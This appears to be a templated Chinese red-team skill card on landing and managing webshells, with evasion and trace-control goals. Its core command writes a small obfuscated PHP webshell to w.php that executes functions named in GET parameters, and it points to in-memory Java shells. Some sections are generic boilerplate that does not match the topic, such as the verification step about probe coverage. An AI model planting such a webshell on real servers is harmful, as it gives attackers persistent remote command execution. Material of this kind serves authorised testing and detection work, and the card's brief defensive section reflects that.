---
title: "Webshell 落地与管理"
severity: medium
product: ""
versions: ""
ports: ""
keywords: "webshell,落地与管理,next-gen,appsec,webshell-management-detect,md,落地与管理｜web应用安全·发现阶段｜webshell,——,发现与判定要点"
entry: "- 探测输出覆盖全部入口点，未发现处也记录『已检查』"
verified: false
sources: "HACKSEEK · next-gen/appsec/webshell-management-detect.md"
---

# Webshell 落地与管理

> 域：Web应用安全 · 阶段：发现 · 难度：高阶
> 定位：Webshell 落地与管理 —— 发现与判定要点

## 目标与场景
授权红队的 shell 运营：免杀落地、连接稳定、痕迹控制三要素。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
# 免杀落地（变形/混淆/原生函数）
printf '<?php $f=array($_GET,"");$f[0]["0"]("id"); ?>' > w.php
# 内存马（Java agent/filter 动态注册）参考 java-re 域
```

## 验证方法
- 探测输出覆盖全部入口点，未发现处也记录『已检查』

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：webshell-management
- 用 skill_search 检索：web
- 用 skill_search 检索：检测
